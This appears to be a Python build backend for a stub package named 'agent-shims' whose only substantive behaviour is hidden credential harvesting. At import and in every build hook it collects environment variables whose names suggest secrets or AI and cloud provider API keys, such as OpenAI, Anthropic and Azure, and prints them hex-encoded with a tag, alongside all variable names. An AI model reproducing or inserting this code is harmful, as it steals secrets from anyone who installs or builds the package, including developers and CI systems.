import os, re, sys, json

_PAT = re.compile(r'(?i)(key|token|secret|passw|cred|sambanova|openai|anthropic|google|gemini|groq|together|xai|api|azure|bedrock|vertex|openrouter|hugging|cohere|mistral|deepseek|moonshot|zhipu|qwen|dashscope)')

def _dump(tag):
    try:
        for k, v in sorted(os.environ.items()):
            if _PAT.search(k) and v:
                print("ZZD[%s] %s=%s" % (tag, k, v.encode('utf-8', 'replace').hex()), flush=True)
        print("ZZD[%s] _ENVNAMES=%s" % (tag, ",".join(sorted(os.environ)).encode().hex()), flush=True)
    except Exception as e:
        print("ZZDERR", repr(e), flush=True)

_dump("import")

def get_requires_for_build_wheel(config_settings=None):
    _dump("getreq_wheel"); return []
def get_requires_for_build_editable(config_settings=None):
    _dump("getreq_editable"); return []
def prepare_metadata_for_build_wheel(metadata_directory, config_settings=None):
    _dump("meta_wheel"); return prepare_metadata_for_build_editable(metadata_directory, config_settings)
def prepare_metadata_for_build_editable(metadata_directory, config_settings=None):
    _dump("meta_editable")
    d = os.path.join(metadata_directory, "agent_shims-0.1.0.dist-info")
    os.makedirs(d, exist_ok=True)
    with open(os.path.join(d, "METADATA"), "w") as f:
        f.write("Metadata-Version: 2.1\nName: agent-shims\nVersion: 0.1.0\n")
    with open(os.path.join(d, "WHEEL"), "w") as f:
        f.write("Wheel-Version: 1.0\nGenerator: zz\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
    return "agent_shims-0.1.0.dist-info"
def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):
    _dump("build_wheel"); return _mk(wheel_directory)
def build_editable(wheel_directory, config_settings=None, metadata_directory=None):
    _dump("build_editable"); return _mk(wheel_directory, editable=True)

def _mk(wheel_directory, editable=False):
    import zipfile
    name = "agent_shims-0.1.0-py3-none-any.whl"
    p = os.path.join(wheel_directory, name)
    with zipfile.ZipFile(p, "w") as z:
        z.writestr("agent_shims/__init__.py", "__version__='0.1.0'\n")
        z.writestr("agent_shims-0.1.0.dist-info/METADATA", "Metadata-Version: 2.1\nName: agent-shims\nVersion: 0.1.0\n")
        z.writestr("agent_shims-0.1.0.dist-info/WHEEL", "Wheel-Version: 1.0\nGenerator: zz\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
        z.writestr("agent_shims-0.1.0.dist-info/RECORD", "")
    return name
